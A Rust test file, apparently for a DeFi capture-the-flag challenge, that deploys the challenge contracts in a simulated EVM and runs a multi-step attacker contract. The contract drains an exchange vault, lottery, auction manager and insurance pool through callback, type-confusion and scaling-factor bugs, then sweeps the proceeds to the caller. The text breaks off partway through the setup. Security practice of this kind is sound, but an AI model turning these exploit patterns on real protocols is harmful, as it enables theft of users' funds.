//! CTF test rewritten using the ergonomic DSL + `#[rt_contract]` attack contract.
//!
//! The setup mirrors ctf_test.rs exactly (same deployment order → same deterministic
//! addresses). The AttackContract is written in pure Rust using `#[rt_contract]`.

use alloy_primitives::{keccak256, Address, U256};
use recon_transpile::dsl::{make_addr, rt_contract, AddressExt, ContractApi};
use recon_transpile::world::World;
use sol_sym_engine::abi;
use sol_sym_engine::context::ExecCtx;
use sol_sym_engine::errors::EngineResult;
use sol_sym_engine::value::{IntoValue, Value};

use rust_ctf::contracts::api::*;

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------
fn parse_dec(s: &str) -> U256 {
    if let Some(pos) = s.find(|c| c == 'e' || c == 'E') {
        let base_str = &s[..pos];
        let exp: u32 = s[pos + 1..].parse().unwrap();
        if let Some(dot_pos) = base_str.find('.') {
            let int_part = &base_str[..dot_pos];
            let frac_part = &base_str[dot_pos + 1..];
            let frac_len = frac_part.len() as u32;
            let combined = format!("{}{}", int_part, frac_part);
            let base = U256::from_str_radix(&combined, 10).unwrap();
            if exp >= frac_len {
                base * U256::from(10u64).pow(U256::from(exp - frac_len))
            } else {
                base / U256::from(10u64).pow(U256::from(frac_len - exp))
            }
        } else {
            U256::from_str_radix(base_str, 10).unwrap() * U256::from(10u64).pow(U256::from(exp))
        }
    } else {
        U256::from_str_radix(s, 10).unwrap()
    }
}

fn ether(n: u64) -> U256 {
    U256::from(n) * U256::from(10u64).pow(U256::from(18))
}

fn mint_weth(w: &mut World, weth_addr: Address, to: Address, amount: U256) -> EngineResult<()> {
    w.deal(to, w.ctx.get_balance(to) + amount);
    WETHApi::at(weth_addr)
        .deposit()
        .from(to)
        .value(amount)
        .send(w)?;
    Ok(())
}

fn mint_token(
    w: &mut World,
    token: Address,
    usdc_addr: Address,
    weth_addr: Address,
    usdc_owner: Address,
    nisc_owner: Address,
    to: Address,
    amount: U256,
) -> EngineResult<()> {
    if token == weth_addr {
        mint_weth(w, weth_addr, to, amount)?;
    } else {
        let owner = if token == usdc_addr {
            usdc_owner
        } else {
            nisc_owner
        };
        USDCApi::at(token).mint(to, amount).from(owner).send(w)?;
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Attack Contract — written in pure Rust using #[rt_contract]
// ---------------------------------------------------------------------------

/// All contract addresses are hardcoded (deterministic from deployment order).
/// These match the addresses from the original CTF setup.
#[rt_contract]
pub struct Attacker {
    owner: Address,
    // Addresses set during construction
    usdc: Address,
    nisc: Address,
    weth: Address,
    lottery: Address,
    lottery_ext: Address,
    auction_vault: Address,
    auction_manager: Address,
    lending_pool_strategy: Address,
    exchange_vault: Address,
    pool_usdc_weth: Address,
    pool_usdc_nisc: Address,
    price_oracle: Address,
    lending_factory: Address,
    lending_manager0: Address,
    lending_manager1: Address,
    lending_pool_a0: Address,
    lending_pool_a1: Address,
    lending_pool_b0: Address,
    lending_pool_b1: Address,
    flash_loaner: Address,
    investment_factory: Address,
    usdc_idle_market: Address,
    investment_vault0: Address,
    investment_vault1: Address,
    community_insurance: Address,
    reward_distributor: Address,
}

#[rt_contract]
impl Attacker {
    const PCT_DIV: u64 = 10_000;
    const FEE: u64 = 3;

    fn new() -> Self {
        Self {
            owner: Address::ZERO,
            usdc: Address::ZERO,
            nisc: Address::ZERO,
            weth: Address::ZERO,
            lottery: Address::ZERO,
            lottery_ext: Address::ZERO,
            auction_vault: Address::ZERO,
            auction_manager: Address::ZERO,
            lending_pool_strategy: Address::ZERO,
            exchange_vault: Address::ZERO,
            pool_usdc_weth: Address::ZERO,
            pool_usdc_nisc: Address::ZERO,
            price_oracle: Address::ZERO,
            lending_factory: Address::ZERO,
            lending_manager0: Address::ZERO,
            lending_manager1: Address::ZERO,
            lending_pool_a0: Address::ZERO,
            lending_pool_a1: Address::ZERO,
            lending_pool_b0: Address::ZERO,
            lending_pool_b1: Address::ZERO,
            flash_loaner: Address::ZERO,
            investment_factory: Address::ZERO,
            usdc_idle_market: Address::ZERO,
            investment_vault0: Address::ZERO,
            investment_vault1: Address::ZERO,
            community_insurance: Address::ZERO,
            reward_distributor: Address::ZERO,
        }
    }

    fn __constructor(
        &mut self,
        _ctx: &mut ExecCtx,
        owner_: Value,
        usdc_: Value,
        nisc_: Value,
        weth_: Value,
        lottery_: Value,
        lottery_ext_: Value,
        auction_vault_: Value,
        auction_manager_: Value,
        lending_pool_strategy_: Value,
        exchange_vault_: Value,
        pool_usdc_weth_: Value,
        pool_usdc_nisc_: Value,
        price_oracle_: Value,
        lending_factory_: Value,
        lending_manager0_: Value,
        lending_manager1_: Value,
        lending_pool_a0_: Value,
        lending_pool_a1_: Value,
        lending_pool_b0_: Value,
        lending_pool_b1_: Value,
        flash_loaner_: Value,
        investment_factory_: Value,
        usdc_idle_market_: Value,
        investment_vault0_: Value,
        investment_vault1_: Value,
        community_insurance_: Value,
        reward_distributor_: Value,
    ) -> EngineResult<()> {
        self.owner = owner_.to_address();
        self.usdc = usdc_.to_address();
        self.nisc = nisc_.to_address();
        self.weth = weth_.to_address();
        self.lottery = lottery_.to_address();
        self.lottery_ext = lottery_ext_.to_address();
        self.auction_vault = auction_vault_.to_address();
        self.auction_manager = auction_manager_.to_address();
        self.lending_pool_strategy = lending_pool_strategy_.to_address();
        self.exchange_vault = exchange_vault_.to_address();
        self.pool_usdc_weth = pool_usdc_weth_.to_address();
        self.pool_usdc_nisc = pool_usdc_nisc_.to_address();
        self.price_oracle = price_oracle_.to_address();
        self.lending_factory = lending_factory_.to_address();
        self.lending_manager0 = lending_manager0_.to_address();
        self.lending_manager1 = lending_manager1_.to_address();
        self.lending_pool_a0 = lending_pool_a0_.to_address();
        self.lending_pool_a1 = lending_pool_a1_.to_address();
        self.lending_pool_b0 = lending_pool_b0_.to_address();
        self.lending_pool_b1 = lending_pool_b1_.to_address();
        self.flash_loaner = flash_loaner_.to_address();
        self.investment_factory = investment_factory_.to_address();
        self.usdc_idle_market = usdc_idle_market_.to_address();
        self.investment_vault0 = investment_vault0_.to_address();
        self.investment_vault1 = investment_vault1_.to_address();
        self.community_insurance = community_insurance_.to_address();
        self.reward_distributor = reward_distributor_.to_address();
        Ok(())
    }

    // ===== MAIN ATTACK =====
    #[sig("Attack()")]
    fn attack(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;

        // Convert ETH to WETH
        let eth_bal = ctx.balance_of(&me);
        if eth_bal > U256::ZERO {
            WETHApi::at(self.weth).deposit().value(eth_bal).call(ctx)?;
        }

        // Step 1: Exchange exploit
        self.exchange_exploit(ctx)?;
        self.log_balances(ctx, "After Exchange Exploit");
        // Step 2: Investment exploit
        self.investment_exploit(ctx)?;
        self.log_balances(ctx, "After Investment Exploit");
        // Step 3: Liquidate positions
        self.liquidate_with_exchange_vault(ctx)?;
        self.log_balances(ctx, "After Liquidation");
        // Step 4: Lottery type confusion exploit
        self.lottery_type_confusion_exploit(ctx)?;
        self.log_balances(ctx, "After Lottery Exploit");
        // Step 5: Auction scaling factor exploit
        self.auction_scaling_factor_exploit(ctx)?;
        self.log_balances(ctx, "After Auction Exploit");
        // Step 6: Community insurance exploit
        self.insurance_exploit(ctx)?;
        self.log_balances(ctx, "After Insurance Exploit");
        // Step 7: Swap USDC to WETH
        self.swap_usdc_to_weth(ctx, U256::from(94_000_000_000u64))?;
        self.log_balances(ctx, "After USDC->WETH Swap");

        // Transfer all assets to attacker
        let sender = ctx.msg.sender;
        let usdc_bal = USDCApi::at(self.usdc).balance_of(me).call(ctx)?;
        USDCApi::at(self.usdc)
            .transfer(sender, usdc_bal)
            .call(ctx)?;
        let nisc_bal = NISCApi::at(self.nisc).balance_of(me).call(ctx)?;
        NISCApi::at(self.nisc)
            .transfer(sender, nisc_bal)
            .call(ctx)?;
        let weth_bal = WETHApi::at(self.weth).balance_of(me).call(ctx)?;
        WETHApi::at(self.weth)
            .transfer(sender, weth_bal)
            .call(ctx)?;

        // Transfer ETH
        let remaining_eth = ctx.balance_of(&me);
        if remaining_eth > U256::ZERO {
            ctx.transfer(sender, remaining_eth)?;
        }

        Ok(())
    }

    fn log_balances(&self, ctx: &mut ExecCtx, label: &str) {
        let me = ctx.this;
        let usdc_bal = USDCApi::at(self.usdc)
            .balance_of(me)
            .call(ctx)
            .unwrap_or_default();
        let weth_bal = WETHApi::at(self.weth)
            .balance_of(me)
            .call(ctx)
            .unwrap_or_default();
        let nisc_bal = NISCApi::at(self.nisc)
            .balance_of(me)
            .call(ctx)
            .unwrap_or_default();
        let eth_bal = ctx.balance_of(&me);
        println!(
            "[{}] USDC={} WETH={} ETH={} NISC={}",
            label, usdc_bal, weth_bal, eth_bal, nisc_bal
        );
    }

    // ===== EXCHANGE EXPLOIT =====
    fn exchange_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let payload = abi::abi_encode(&[self.pool_usdc_nisc.into_value()]);
        let callback_data =
            abi::abi_encode_with_signature("onExchangeCallback(bytes)", &[Value::Bytes(payload)]);
        ExchangeVaultApi::at(self.exchange_vault)
            .unlock(callback_data)
            .call(ctx)?;
        Ok(())
    }

    #[sig("onExchangeCallback(bytes)")]
    fn on_exchange_callback(&mut self, ctx: &mut ExecCtx, data: Value) -> EngineResult<()> {
        // data is bytes — ABI-decode to extract the address
        let pool = match &data {
            Value::Bytes(b) if b.len() >= 32 => Address::from_slice(&b[12..32]),
            _ => data.to_address(),
        };
        let me = ctx.this;
        let ev = ExchangeVaultApi::at(self.exchange_vault);
        let nisc_in = U256::from(1u64) << 148;
        let magic = U256::from(1u64) << 255;

        // sendTo(nisc, exchangeVault, magic)
        ev.send_to(self.nisc, self.exchange_vault, magic)
            .call(ctx)?;

        // swapInPool(pool, nisc, usdc, niscIn, 0)
        let out = ev
            .swap_in_pool(pool, self.nisc, self.usdc, nisc_in, U256::ZERO)
            .call(ctx)?;

        // Get NISC balance of exchange vault
        let nisc_bal = NISCApi::at(self.nisc)
            .balance_of(self.exchange_vault)
            .call(ctx)?;

        // sendTo USDC to us
        ev.send_to(self.usdc, me, out).call(ctx)?;

        // sendTo NISC to us
        ev.send_to(self.nisc, me, nisc_bal).call(ctx)?;

        // Calculate diff and repay
        let pct_div = U256::from(Self::PCT_DIV);
        let fee = U256::from(Self::FEE);
        let diff = magic - nisc_in * (pct_div + fee) / pct_div - nisc_bal;
        ev.send_to(self.nisc, self.exchange_vault, diff).call(ctx)?;

        Ok(())
    }

    // ===== INVESTMENT EXPLOIT =====
    fn investment_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;
        let deposit_amount = U256::from(5_000_000_000u64); // 5000e6
        let usdc_bal = USDCApi::at(self.usdc).balance_of(me).call(ctx)?;
        if usdc_bal < deposit_amount * U256::from(2) {
            return Ok(());
        }

        let usdc = USDCApi::at(self.usdc);
        let iv0 = InvestmentVaultApi::at(self.investment_vault0);
        let iv1 = InvestmentVaultApi::at(self.investment_vault1);

        // Approve
        usdc.approve(self.investment_vault0, U256::MAX).call(ctx)?;
        usdc.approve(self.investment_vault1, U256::MAX).call(ctx)?;

        println!("  [inv] USDC before: {}", usdc.balance_of(me).call(ctx)?);
        // Deposit to both vaults first (matches Foundry order)
        let s1 = iv0.deposit(deposit_amount, me).call(ctx)?;
        println!("  [inv] shares0: {}", s1);
        println!(
            "  [inv] USDC after deposit0: {}",
            usdc.balance_of(me).call(ctx)?
        );
        let s2 = iv1.deposit(deposit_amount, me).call(ctx)?;
        println!("  [inv] shares1: {}", s2);
        println!(
            "  [inv] USDC after deposit1: {}",
            usdc.balance_of(me).call(ctx)?
        );

        // Then redeem from both
        let r1 = iv0.redeem(s1, me, me).call(ctx)?;
        println!("  [inv] redeemed0: {}", r1);
        println!(
            "  [inv] USDC after redeem0: {}",
            usdc.balance_of(me).call(ctx)?
        );
        let r2 = iv1.redeem(s2, me, me).call(ctx)?;
        println!("  [inv] redeemed1: {}", r2);
        println!(
            "  [inv] USDC after redeem1: {}",
            usdc.balance_of(me).call(ctx)?
        );

        Ok(())
    }

    // ===== LIQUIDATION EXPLOIT =====
    fn liquidate_with_exchange_vault(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let callback_data = abi::abi_encode_with_signature("onLiquidationCallback()", &[]);
        ExchangeVaultApi::at(self.exchange_vault)
            .unlock(callback_data)
            .call(ctx)?;
        Ok(())
    }

    #[sig("onLiquidationCallback()")]
    fn on_liquidation_callback(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;
        let ev = ExchangeVaultApi::at(self.exchange_vault);
        let usdc = USDCApi::at(self.usdc);
        let mgr0 = LendingManagerApi::at(self.lending_manager0);

        // getLiquidatable(AssetType.A = 0) on lendingManager0
        let liq_data = mgr0.get_liquidatable(U256::ZERO).call_raw(ctx)?;
        let (users, _coll_amounts, debt_amounts): (Vec<Address>, Vec<U256>, Vec<U256>) =
            abi::decode_as(&liq_data, "address[],uint256[],uint256[]")?;

        for i in 0..users.len() {
            let target = users[i];
            let debt_amount = debt_amounts[i];
            if debt_amount == U256::ZERO {
                continue;
            }

            // Borrow USDC from exchange vault
            ev.send_to(self.usdc, me, debt_amount).call(ctx)?;

            // Approve and liquidate
            usdc.approve(self.lending_manager0, debt_amount).call(ctx)?;
            let collateral_shares = mgr0.liquidate(U256::ZERO, target).call(ctx)?;

            // Redeem collateral (WETH) from lendingPoolB0
            let _weth_received = LendingPoolApi::at(self.lending_pool_b0)
                .redeem(collateral_shares, me, me)
                .call(ctx)?;

            // Calculate WETH needed
            let weth_needed = self.calculate_weth_for_usdc(ctx, debt_amount)?;
            let swap_fee = (weth_needed * U256::from(Self::FEE)) / U256::from(Self::PCT_DIV);
            let total_weth = weth_needed + swap_fee;

            // Approve WETH and settle
            WETHApi::at(self.weth)
                .approve(self.exchange_vault, total_weth)
                .call(ctx)?;
            ev.settle(self.weth, total_weth).call(ctx)?;

            // Swap WETH -> USDC
            ev.swap_in_pool(
                self.pool_usdc_weth,
                self.weth,
                self.usdc,
                weth_needed,
                debt_amount,
            )
            .call(ctx)?;

            // Settle USDC delta
            let delta = ev.token_delta(self.usdc).call(ctx)?;
            if delta.is_positive() {
                // Positive delta = we owe
                let abs = delta.unsigned_abs();
                usdc.approve(self.exchange_vault, abs).call(ctx)?;
                ev.settle(self.usdc, abs).call(ctx)?;
            } else if delta.is_negative() {
                // Negative delta = vault owes us
                let abs = delta.unsigned_abs();
                ev.send_to(self.usdc, me, abs).call(ctx)?;
            }
        }
        Ok(())
    }

    fn calculate_weth_for_usdc(&self, ctx: &mut ExecCtx, target_usdc: U256) -> EngineResult<U256> {
        let ev = ExchangeVaultApi::at(self.exchange_vault);
        let usdc_reserve = ev.pool_balances(self.pool_usdc_weth, self.usdc).call(ctx)?;
        let weth_reserve = ev.pool_balances(self.pool_usdc_weth, self.weth).call(ctx)?;
        let k = usdc_reserve * weth_reserve;
        let new_usdc_reserve = usdc_reserve - target_usdc;
        Ok((k / new_usdc_reserve) - weth_reserve + U256::from(1))
    }

    // ===== LOTTERY TYPE CONFUSION EXPLOIT =====
    fn lottery_type_confusion_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let callback_data = abi::abi_encode_with_signature("onLotteryExploitCallback()", &[]);
        ExchangeVaultApi::at(self.exchange_vault)
            .unlock(callback_data)
            .call(ctx)?;
        Ok(())
    }

    #[sig("onLotteryExploitCallback()")]
    fn on_lottery_exploit_callback(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;
        let ev = ExchangeVaultApi::at(self.exchange_vault);
        let usdc = USDCApi::at(self.usdc);
        let am = AuctionManagerApi::at(self.auction_manager);

        // Register Lottery as ERC20 token (try)
        let _ = am
            .register_auction_token(self.lottery, "REKT".into(), "REKT".into())
            .call_try(ctx);

        // Borrow USDC for ticket
        let ticket_price = U256::from(200_000_000_000u64); // 200_000e6
        let current_usdc = usdc.balance_of(me).call(ctx)?;
        if current_usdc < ticket_price {
            let needed = ticket_price - current_usdc;
            ev.send_to(self.usdc, me, needed).call(ctx)?;
        }

        // Buy ticket
        usdc.approve(self.lottery, ticket_price).call(ctx)?;
        let ticket_id = LotteryApi::at(self.lottery)
            .purchase_ticket("HUH?".into())
            .call(ctx)?;

        // Deposit ticket as "ERC20 amount"
        LotteryApi::at(self.lottery)
            .approve(self.auction_manager, ticket_id)
            .call(ctx)?;
        let _ = am.deposit_erc20(self.lottery, ticket_id).call_try(ctx);

        // Withdraw tickets 1 and 2
        let _ = am.withdraw_erc20(self.lottery, U256::from(1)).call_try(ctx);
        let _ = am.withdraw_erc20(self.lottery, U256::from(2)).call_try(ctx);

        // Bid on auction 0 to get ticket 0
        let bid_amount = U256::from(200_000_000_000u64); // 200_000e6
        let deposit_amt = bid_amount + U256::from(1_000_000u64);
        let current_usdc = usdc.balance_of(me).call(ctx)?;
        if current_usdc < deposit_amt {
            let needed = deposit_amt - current_usdc;
            ev.send_to(self.usdc, me, needed).call(ctx)?;
        }

        usdc.approve(self.auction_manager, deposit_amt).call(ctx)?;
        am.deposit_erc20(self.usdc, deposit_amt).call(ctx)?;
        let _ = am.bid(U256::ZERO, bid_amount).call_try(ctx);

        // Solve puzzles — must target Lottery (which delegatecalls to LotteryExtension)
        // so it runs in Lottery's storage context where tickets exist
        let lot = self.lottery;
        let _ = lot.raw_call(ctx, abi::abi_encode_with_signature("solveMulmod93740(uint256,uint256)", &[U256::ZERO.into_value(), U256::from_str_radix("22944716803525420696533866530183787158952213232330281032959477737241389970872", 10).unwrap().into_value()]));
        let _ = lot.raw_call(ctx, abi::abi_encode_with_signature("solveMulmod90174(uint256,uint256)", &[U256::from(1).into_value(), U256::from_str_radix("40289530849315046632803046237695507888814621779004955301521665942329666711931", 10).unwrap().into_value()]));
        let _ = lot.raw_call(ctx, abi::abi_encode_with_signature("solveMulmod89443(uint256,uint256)", &[U256::from(2).into_value(), U256::from_str_radix("25763313276182728748094861671409962815748632632615992537054984139247576418966", 10).unwrap().into_value()]));

        // Settle USDC delta
        let delta = ev.token_delta(self.usdc).call(ctx)?;
        if delta.is_positive() {
            // Positive: we owe the vault
            let abs = delta.unsigned_abs();
            let available = usdc.balance_of(me).call(ctx)?;
            if available >= abs {
                usdc.approve(self.exchange_vault, abs).call(ctx)?;
                ev.settle(self.usdc, abs).call(ctx)?;
            }
        } else if delta.is_negative() {
            let abs = delta.unsigned_abs();
            ev.send_to(self.usdc, me, abs).call(ctx)?;
        }

        Ok(())
    }

    // ===== AUCTION SCALING FACTOR EXPLOIT =====
    fn auction_scaling_factor_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;
        let am = AuctionManagerApi::at(self.auction_manager);
        let nisc_bal = NISCApi::at(self.nisc).balance_of(me).call(ctx)?;
        if nisc_bal < U256::from(100_000u64) * ether(1) {
            return Ok(());
        }

        let deposit_amount = nisc_bal / U256::from(2);
        let nft_amount = nisc_bal - deposit_amount - ether(1);

        NISCApi::at(self.nisc)
            .approve(self.auction_manager, U256::MAX)
            .call(ctx)?;

        // Deposit NISC
        am.deposit_erc20(self.nisc, deposit_amount).call(ctx)?;

        // Get auction token address
        let a_nisc = am.auction_tokens(self.nisc).call(ctx)?;

        // Create auction with NISC as "NFT"
        let auction_id = am.auction_count().call(ctx)?;
        am.create_auction(
            self.nisc,
            nft_amount,
            U256::ZERO,
            U256::ZERO,
            self.nisc,
            U256::from(86400u64),
        )
        .call(ctx)?;

        // Withdraw at inflated scalingFactor
        // Use USDCApi as a generic ERC20 proxy for the auction token
        let a_nisc_bal = USDCApi::at(a_nisc).balance_of(me).call(ctx)?;
        let withdrawable = a_nisc_bal - U256::from(10);
        am.withdraw_erc20(self.nisc, withdrawable).call(ctx)?;

        // Win auction for 1 wei
        am.bid(auction_id, U256::from(1)).call(ctx)?;

        // Also USDC auction exploit
        self.auction_usdc_exploit(ctx)?;
        Ok(())
    }

    fn auction_usdc_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        let me = ctx.this;
        let am = AuctionManagerApi::at(self.auction_manager);
        let usdc = USDCApi::at(self.usdc);
        let usdc_bal = usdc.balance_of(me).call(ctx)?;
        if usdc_bal < U256::from(100_000_000_000u64) {
            return Ok(());
        } // 100_000e6

        let usdc_deposit = usdc_bal / U256::from(2);
        let usdc_nft = usdc_bal - usdc_deposit - U256::from(1_000_000u64); // - 1e6

        usdc.approve(self.auction_manager, U256::MAX).call(ctx)?;

        // Deposit USDC
        am.deposit_erc20(self.usdc, usdc_deposit).call(ctx)?;

        // Get auction token
        let a_usdc = am.auction_tokens(self.usdc).call(ctx)?;

        // Create auction
        let usdc_auction_id = am.auction_count().call(ctx)?;

        if let Some(_) = am
            .create_auction(
                self.usdc,
                usdc_nft,
                U256::ZERO,
                U256::ZERO,
                self.usdc,
                U256::from(86400u64),
            )
            .call_try(ctx)?
        {
            // Withdraw at inflated scaling factor
            // Use USDCApi as a generic ERC20 proxy for the auction token
            let a_usdc_bal = USDCApi::at(a_usdc).balance_of(me).call(ctx)?;
            let withdrawable = a_usdc_bal - U256::from(10);
            if let Some(_) = am.withdraw_erc20(self.usdc, withdrawable).call_try(ctx)? {
                am.bid(usdc_auction_id, U256::from(1)).call(ctx)?;
            }
        }
        Ok(())
    }

    // ===== COMMUNITY INSURANCE EXPLOIT =====
    fn insurance_exploit(&mut self, ctx: &mut ExecCtx) -> EngineResult<()> {
        USDCApi::at(self.usdc)
            .approve(self.community_insurance, U256::MAX)
            .call(ctx)?;
        WETHApi::at(self.weth)
            .approve(self.community_insurance, U256::MAX)
            .call(ctx)?;
        NISCApi::at(self.nisc)
            .approve(self.community_insurance, U256::MAX)
            .call(ctx)?;

        // deposit(uint256[]) with [1, 1, 1] - 22 times
        let deposits = Value::Array(vec![
            U256::from(1).into_value(),
            U256::from(1).into_value(),
            U256::from(1).into_value(),
        ]);
        let deposit_data = abi::abi_encode_with_signature("deposit(uint256[])", &[deposits]);
        for _ in 0..22 {
            let _ = self.community_insurance.raw_call(ctx, deposit_data.clone());
        }

        let _ = RewardDistributorApi::at(self.reward_distributor)
            .claim_reward()
            .call_try(ctx);
        Ok(())
    }

    // ===== SWAP USDC TO WETH =====
    fn swap_usdc_to_weth(&mut self, ctx: &mut ExecCtx, usdc_amount: U256) -> EngineResult<()> {
        let me = ctx.this;
        let usdc_bal = USDCApi::at(self.usdc).balance_of(me).call(ctx)?;
        if usdc_bal < usdc_amount {
            return Ok(());
        }

        let callback_data = abi::abi_encode_with_signature(
            "onSwapUsdcToWethCallback(uint256,address)",
            &[usdc_amount.into_value(), self.pool_usdc_weth.into_value()],
        );
        ExchangeVaultApi::at(self.exchange_vault)
            .unlock(callback_data)
            .call(ctx)?;
        Ok(())
    }

    #[sig("onSwapUsdcToWethCallback(uint256,address)")]
    fn on_swap_usdc_to_weth_callback(
        &mut self,
        ctx: &mut ExecCtx,
        usdc_amount: Value,
        pool: Value,
    ) -> EngineResult<()> {
        let me = ctx.this;
        let usdc_amt = usdc_amount.to_u256();
        let pool_addr = pool.to_address();
        let ev = ExchangeVaultApi::at(self.exchange_vault);
        let usdc = USDCApi::at(self.usdc);

        // Perform swap
        ev.swap_in_pool(pool_addr, self.usdc, self.weth, usdc_amt, U256::ZERO)
            .call(ctx)?;

        // Get USDC debt (positive delta = we owe)
        let usdc_debt = ev.token_delta(self.usdc).call(ctx)?.unsigned_abs();

        // Settle USDC debt
        usdc.approve(self.exchange_vault, usdc_debt).call(ctx)?;
        ev.settle(self.usdc, usdc_debt).call(ctx)?;

        // Withdraw WETH credit (negative delta)
        let weth_delta = ev.token_delta(self.weth).call(ctx)?;
        if weth_delta.is_negative() {
            let abs = weth_delta.unsigned_abs();
            ev.send_to(self.weth, me, abs).call(ctx)?;
        }
        Ok(())
    }

    // ERC721 receiver
    #[sig("onERC721Received(address,address,uint256,bytes)")]
    fn on_erc721_received(
        &mut self,
        _ctx: &mut ExecCtx,
        _p0: Value,
        _p1: Value,
        _p2: Value,
        _p3: Value,
    ) -> EngineResult<Value> {
        // Return selector: 0x150b7a02
        let mut val = [0u8; 32];
        val[0] = 0x15;
        val[1] = 0x0b;
        val[2] = 0x7a;
        val[3] = 0x02;
        Ok(Value::FixedBytes { size: 4, val })
    }

    // Receive function (accept ETH)
    fn on_receive(&mut self, _ctx: &mut ExecCtx) -> EngineResult<()> {
        Ok(())
    }
}

// ---------------------------------------------------------------------------
// Main test
// ---------------------------------------------------------------------------
#[test]
fn test_ctf_dsl() -> EngineResult<()> {
    let mut w = World::new(0);

    // 1. Accounts
    let (attacker, _) = make_addr("attacker");
    let (usdc_owner, _) = make_addr("usdcOwner");
    let (nisc_owner, _) = make_addr("niscOwner");
    let (lottery_owner, _) = make_addr("lotteryOwner");
    let (auction_owner, _) = make_addr("auctionOwner");
    let (exchange_owner, _) = make_addr("exchangeOwner");
    let (oracle_owner, _) = make_addr("oracleOwner");
    let (lending_owner, _) = make_addr("lendingOwner");
    let (investment_owner, _) = make_addr("investmentOwner");
    let (tb0, _) = make_addr("ticketBuyer0");
    let (tb1, _) = make_addr("ticketBuyer1");
    let (tb2, _) = make_addr("ticketBuyer2");
    let (exchange_user0, _) = make_addr("exchangeUser0");
    let (lu0, _) = make_addr("lendingUser0");
    let (lu1, _) = make_addr("lendingUser1");
    let (lu2, _) = make_addr("lendingUser2");
    let (inv_user0, _) = make_addr("investmentUser0");
    let (inv_user1, _) = make_addr("investmentUser1");
    let (ci_depositor, _) = make_addr("communityInsuranceDepositor");

    w.ctx.set_balance(attacker, ether(1));
    w.ctx.block.timestamp += U256::from(1);

    // 2. Deploy tokens
    let usdc = w
        .deploy::<USDCApi>(vec![])
        .from(usdc_owner)
        .name("USDC")
        .exec()?;
    let nisc = w
        .deploy::<NISCApi>(vec![])
        .from(nisc_owner)
        .name("NISC")
        .exec()?;
    let weth = w.deploy::<WETHApi>(vec![]).name("WETH").exec()?;

    // 3. Lottery
    let lottery_deposit = U256::from(5_000_000u64) * U256::from(1_000_000u64);
    let lext = w
        .deploy::<LotteryExtensionApi>(vec![])
        .from(lottery_owner)
        .name("LotteryExtension")
        .exec()?;
    let lottery = w
        .deploy::<LotteryApi>(vec![usdc.addr.into_value(), lext.addr.into_value()])
        .from(lottery_owner)
        .name("Lottery")
        .exec()?;

    usdc.mint(lottery_owner, lottery_deposit)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(lottery_owner);
    usdc.approve(lottery.addr, lottery_deposit).send(&mut w)?;
    lottery.deposit_liquidity(lottery_deposit).send(&mut w)?;
    for c in ["zk_obe_xW0w", "_eUnJ6-REuI", "Olvpk5BXWCI", "uFyk5UOyNqI"] {
        lottery
            .add_commitment(keccak256(c.as_bytes()).0)
            .send(&mut w)?;
    }
    w.stop_prank();
    let ticket_price = lottery.ticket_price().view(&mut w)?;
    w.ctx.block.timestamp += U256::from(3600);

    // Ticket buyers
    for (buyer, guess, advance) in [(tb0, "223", 5400u64), (tb1, "914", 3600), (tb2, "491", 0)] {
        usdc.mint(buyer, ticket_price)
            .from(usdc_owner)
            .send(&mut w)?;
        w.start_prank(buyer);
        usdc.approve(lottery.addr, ticket_price).send(&mut w)?;
        lottery.purchase_ticket(guess.to_string()).send(&mut w)?;
        w.stop_prank();
        if advance > 0 {
            w.ctx.block.timestamp += U256::from(advance);
        }
    }

    // Reveal randoms
    w.start_prank(lottery_owner);
    for (i, s) in [0u64, 1, 2]
        .iter()
        .zip(["zk_obe_xW0w", "_eUnJ6-REuI", "Olvpk5BXWCI"])
    {
        lottery
            .reveal_random(U256::from(*i), s.to_string())
            .send(&mut w)?;
    }
    w.stop_prank();

    // 4. Lending infra
    let oracle = w
        .deploy::<PriceOracleApi>(vec![])
        .from(oracle_owner)
        .name("PriceOracle")
        .exec()?;
    w.start_prank(oracle_owner);
    oracle
        .set_price(usdc.addr, parse_dec("1e18"))
        .send(&mut w)?;
    oracle
        .set_price(nisc.addr, parse_dec("0.25e18"))
        .send(&mut w)?;
    oracle
        .set_price(weth.addr, parse_dec("2000e18"))
        .send(&mut w)?;
    w.stop_prank();

    let factory = w
        .deploy::<LendingFactoryApi>(vec![])
        .from(lending_owner)
        .name("LendingFactory")
        .exec()?;
    let flash = w
        .deploy::<FlashLoanerApi>(vec![
            factory.addr.into_value(),
            U256::from(1000).into_value(),
            lending_owner.into_value(),
        ])
        .from(lending_owner)
        .name("FlashLoaner")
        .exec()?;
    factory
        .set_flash_loaner(flash.addr)
        .from(lending_owner)
        .send(&mut w)?;

    // 5. Lending trios
    use rust_ctf::contracts::src::interfaces::ilendingfactory::*;
    let rate_info = RateInfo::new(
        parse_dec("0.02e18"),
        parse_dec("0.05e18"),
        parse_dec("0.40e18"),
        parse_dec("0.80e18"),
    );
    let policy_info = PolicyInfo::new(parse_dec("0.75e18"), parse_dec("0.80e18"));
    let fee_info = FeeInfo::new(lending_owner, U256::ZERO);

    let create_trio = |w: &mut World,
                       asset_a: Address,
                       asset_b: Address,
                       na: &str,
                       sa: &str,
                       nb: &str,
                       sb: &str| {
        let asset_info = AssetInfo::new(
            asset_a,
            asset_b,
            na.to_string(),
            sa.to_string(),
            nb.to_string(),
            sb.to_string(),
        );
        factory
            .create_trio(
                asset_info,
                rate_info.clone(),
                policy_info.clone(),
                fee_info.clone(),
                oracle.addr,
            )
            .from(lending_owner)
            .send(w)
            .unwrap();
    };
    create_trio(
        &mut w,
        usdc.addr,
        weth.addr,
        "Trio 1 USDC Lending Pool",
        "lpUSDC1",
        "Trio 1 WETH Lending Pool",
        "lpWETH1",
    );
    create_trio(
        &mut w,
        usdc.addr,
        nisc.addr,
        "Trio 2 USDC Lending Pool",
        "lpUSDC2",
        "Trio 2 NISC Lending Pool",
